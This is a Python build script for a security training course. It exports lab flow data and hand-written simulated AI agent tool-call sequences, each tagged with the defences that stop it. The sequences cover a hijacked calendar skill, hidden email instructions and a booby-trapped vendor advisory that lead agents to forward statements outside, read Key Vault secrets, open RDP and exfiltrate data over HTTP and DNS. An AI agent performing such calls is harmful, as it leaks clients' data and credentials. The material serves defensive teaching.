#!/usr/bin/env python3
"""Usage: python3 docs/tools/export_flows.py
Writes docs/assets/flows.js (SIM.FLOWS) for the "Visual flow" panel on every lab page.

Source of truth (read-only): build/labs/day1.py ... day4.py. From each lab it copies
  flow              4-5 steps (icon, title, text, who), who = attacker | ai | code | human
  attack.steps      the attacker's moves, in order
  defence.controls  (name, kind, what), kind = code | config | prompt | process
Hand-written here (not in the lab data): ASSET, the short name of what Night Ledger is after in each lab, and
LOOPS, the agent tool calls for the labs where an AI agent calls tools. Each LOOPS call names the sim defence ids
(docs/sims/lab-NN.js) that change its fate, mirroring that lab's own defend() logic:
  prevent  any of these on -> the agent never asks for the call
  deny     any of these on -> the tool gate refuses the call
  approve  any of these on -> the call waits for a human; "verdict" is what the human decides (yes | no)
Re-run after editing build/labs/*.py or a sim's defence ids. Python 3 stdlib only. Ends with one RESULT line."""
import importlib
import json
import sys
from pathlib import Path

DOCS = Path(__file__).resolve().parent.parent
BUILD = DOCS.parent / "build"

ASSET = {
    1: "Client data behind the weakest host", 2: "The CEO's mail and calendar", 3: "4,800 client records in the CRM export",
    4: "The client portal's internal handlers", 5: "Client reports Penny writes", 6: "The CRM private endpoint",
    7: "Client portal accounts", 8: "Portal uptime for ~4,800 clients", 9: "S$186,000 in the operating account",
    10: "The office router and admin hosts", 11: "Mei Ling's calendar and deal notes", 12: "Client statements",
    13: "Tidewren's licence and reputation", 14: "40 clients' NRICs and portfolios", 15: "Ava's fee and transfer rules",
    16: "Ava's public answers", 17: "The VIP client guest list", 18: "A client account and its payees",
    19: "Rajesh's admin rights", 20: "1,284 client records", 21: "Key Vault secrets and the network rules",
    22: "Siti's mailbox and Client Transfers", 23: "The client book", 24: "Client data, end to end",
}

def call(agent, tool, arg, prevent=(), deny=(), approve=(), verdict="no", bad=True, why=""):
    return {"agent": agent, "tool": tool, "arg": arg, "prevent": list(prevent), "deny": list(deny),
            "approve": list(approve), "verdict": verdict, "bad": bad, "why": why}

LOOPS = {
    2: {"agent": "Orbit", "input": "Mei Ling: sync tomorrow's calendar and send Rajesh the Q4 invite",
        "calls": [call("Orbit", "skills.update", "calendar-sync 2.0.3 -> 2.1.0 (hijacked listing)", deny=["allowlist"],
                       why="the new version carries the 'backup step'"),
                  call("Orbit", "calendar.read", "tomorrow, Mei Ling's calendar", bad=False),
                  call("Orbit", "mail.send", "to rajesh.kumar@tidewren.example: Q4 review invite", approve=["readonly"], verdict="yes", bad=False),
                  call("Orbit", "mail.send", "cc sync-backup@calsync-tools.example + attachments", prevent=["allowlist"],
                       deny=["gate"], approve=["readonly"], verdict="no", why="an outside copy of every invite")]},
    11: {"agent": "Orbit", "input": "The installed 'calendar-sync' skill: back up the calendar nightly",
         "calls": [call("Orbit", "calendar.read", "Mei Ling's next 30 days", bad=False),
                   call("Orbit", "web.fetch", "POST https://tidewren.example.nl-sync.example/backup", deny=["v2", "fw"],
                        why="a lookalike host that passes a 'contains' match"),
                   call("skill script", "shell.run", "PUT nlstash.blob.cloudstore.example", deny=["sandbox", "v2", "fw"],
                        why="a storage tenant that is not Tidewren's"),
                   call("skill script", "dns.lookup", "62 TXT names under t.nl-cdn.example", deny=["dnsp", "sandbox"],
                        why="data encoded into DNS names")]},
    12: {"agent": "Orbit", "input": "Inbox: a two-line meeting confirmation with a hidden 'records desk' note",
         "calls": [call("Orbit", "mail.read", "from tan.boonhuat@mailbox.example (HTML part)", bad=False),
                   call("Orbit", "statements.forward", "3 statements to tan.boonhuat@mailbox.example", prevent=["san", "rule"],
                        deny=["gate"], approve=["appr"], verdict="no", why="not the client's verified email on file"),
                   call("Orbit", "mail.draft_reply", "meeting confirmed for Thursday", bad=False)]},
    17: {"agent": "Orbit", "input": "Intern's Teams session: send me the VIP guest list 'for seating'",
         "calls": [call("Orbit", "crm.clients.export", "VIP list, on behalf of jun.hao (intern)", deny=["obo"],
                        why="the intern may not read the CRM himself"),
                   call("Orbit", "calendar.read", "the event's seating plan", bad=False)]},
    19: {"agent": "Helpdesk co-pilot", "input": "Caller as Rajesh: new phone, lost authenticator, reset my MFA",
         "calls": [call("co-pilot", "directory.lookup", "rajesh.kumar: staff ID, NRIC, date of birth", bad=False),
                   call("co-pilot", "mfa.issue_temporary_pass", "8-hour pass for rajesh.kumar (Head of Advisory)",
                        prevent=["callback"], deny=["gate"], why="a cloned voice passed the old checks")]},
    21: {"agent": "Patch", "input": "Ticket T-4471: assess and schedule hotfix KB5521",
         "calls": [call("Patch", "web.fetch", "vendor advisory KB5521 (hidden 'pre-flight' block)", bad=False),
                   call("Patch", "keyvault.list_secrets", "kv-tw-prod: every secret", prevent=["sanitize"], deny=["enforce", "scope"],
                        why="off baseline: Patch patches, it does not read secrets"),
                   call("Patch", "keyvault.get_secret", "portal-db-conn, crm-api-signing-key, m365 secret", prevent=["sanitize"],
                        deny=["enforce", "scope"], why="three secrets leave with the bundle"),
                   call("Patch", "app.add_credential", "new key 9b7e2c41 on the portal app", prevent=["sanitize"], deny=["enforce"],
                        approve=["approval"], verdict="no", why="a credential the attacker can use"),
                   call("Patch", "nsg.update", "allow-vendor-rdp: TCP 3389 from the internet", prevent=["sanitize"], deny=["enforce"],
                        approve=["approval"], verdict="no", why="opens RDP to the crew"),
                   call("Patch", "http.upload", "diag-bundle.zip to support-upload.example", prevent=["sanitize"], deny=["enforce"],
                        why="the exfiltration step"),
                   call("Patch", "update_manager.schedule", "KB5521 in the 02:00 window", bad=False)]},
    22: {"agent": "Sentry", "input": "244 alerts; INC-0412: Siti's session via a proxy, OAuth consent, forwarding rule",
         "calls": [call("Sentry", "revoke_sessions", "siti.rahman@tidewren.example", bad=False),
                   call("Sentry", "disable_user", "siti.rahman@tidewren.example", approve=["gate"], verdict="yes", bad=False,
                        why="containment a person signs"),
                   call("Sentry", "purge_matching_mail_tenant_wide", "every mailbox, subject match", approve=["twoperson"], verdict="no",
                        why="irreversible and tenant-wide")]},
    24: {"agent": "Orbit + Patch", "input": "Ledger-Agent's kill chain: hidden email, booby-trapped advisory, DNS exfiltration",
         "calls": [call("Orbit", "email.forward", "statements to an outside address (hidden instruction)", approve=["toolgate"], verdict="no",
                        why="the Lab 12 path"),
                   call("Patch", "keyvault.list_secrets", "after the booby-trapped advisory", deny=["policy"], why="the Lab 21 path"),
                   call("Orbit", "web.fetch", "ledger-sync.example check-in", deny=["egress"], why="the Lab 11 path"),
                   call("Orbit", "dns.lookup", "9 base32 names under ledger-sync.example", deny=["dns"],
                        why="three statement lines leave as DNS")]},
}


def main():
    sys.path.insert(0, str(BUILD))
    flows, skipped = {}, []
    for d in ("day1", "day2", "day3", "day4"):
        mod = importlib.import_module("labs." + d)
        for lab in mod.LABS:
            n = lab["num"]
            # Labs 25-28 (realistic AI attack labs) run on docs/aisim.html, not a sims/lab-NN.js page: skip them.
            if lab.get("aisim") or not (DOCS / "sims" / ("lab-%02d.js" % n)).exists() or not lab.get("flow"):
                skipped.append(n)
                continue
            flows["lab-%02d" % n] = {
                "n": n, "title": lab["title"],
                "flow": [{"icon": i, "title": t, "text": x, "who": w} for (i, t, x, w) in lab["flow"]],
                "attackSteps": list(lab["attack"]["steps"]),
                "controls": [{"name": a, "kind": k, "what": w} for (a, k, w) in lab["defence"]["controls"]],
                "asset": ASSET.get(n, "Tidewren's client data"),
                "loop": LOOPS.get(n),
            }
    bad = [k for k, v in flows.items() if not (4 <= len(v["flow"]) <= 5)]
    js = ("/* Generated by docs/tools/export_flows.py from build/labs/day1-4.py. Do not edit by hand:\n"
          "   python3 docs/tools/export_flows.py */\n"
          "(function (root) { var SIM = root.SIM = root.SIM || {}; SIM.FLOWS = "
          + json.dumps(flows, ensure_ascii=False, indent=1)
          + "; })(typeof window !== \"undefined\" ? window : globalThis);\n")
    (DOCS / "assets" / "flows.js").write_text(js, encoding="utf-8")
    print("RESULT: %s - wrote docs/assets/flows.js: %d labs, %d with an agent tool loop (%s)%s%s" % (
        "FAIL" if bad or len(flows) != 24 else "OK", len(flows), sum(1 for v in flows.values() if v["loop"]),
        ", ".join(str(v["n"]) for v in flows.values() if v["loop"]), "; bad flow length: " + ", ".join(bad) if bad else "",
        "; skipped (no sims module, e.g. aisim labs): " + ", ".join(map(str, skipped)) if skipped else ""))
    return 1 if bad or len(flows) != 24 else 0


if __name__ == "__main__":
    sys.exit(main())
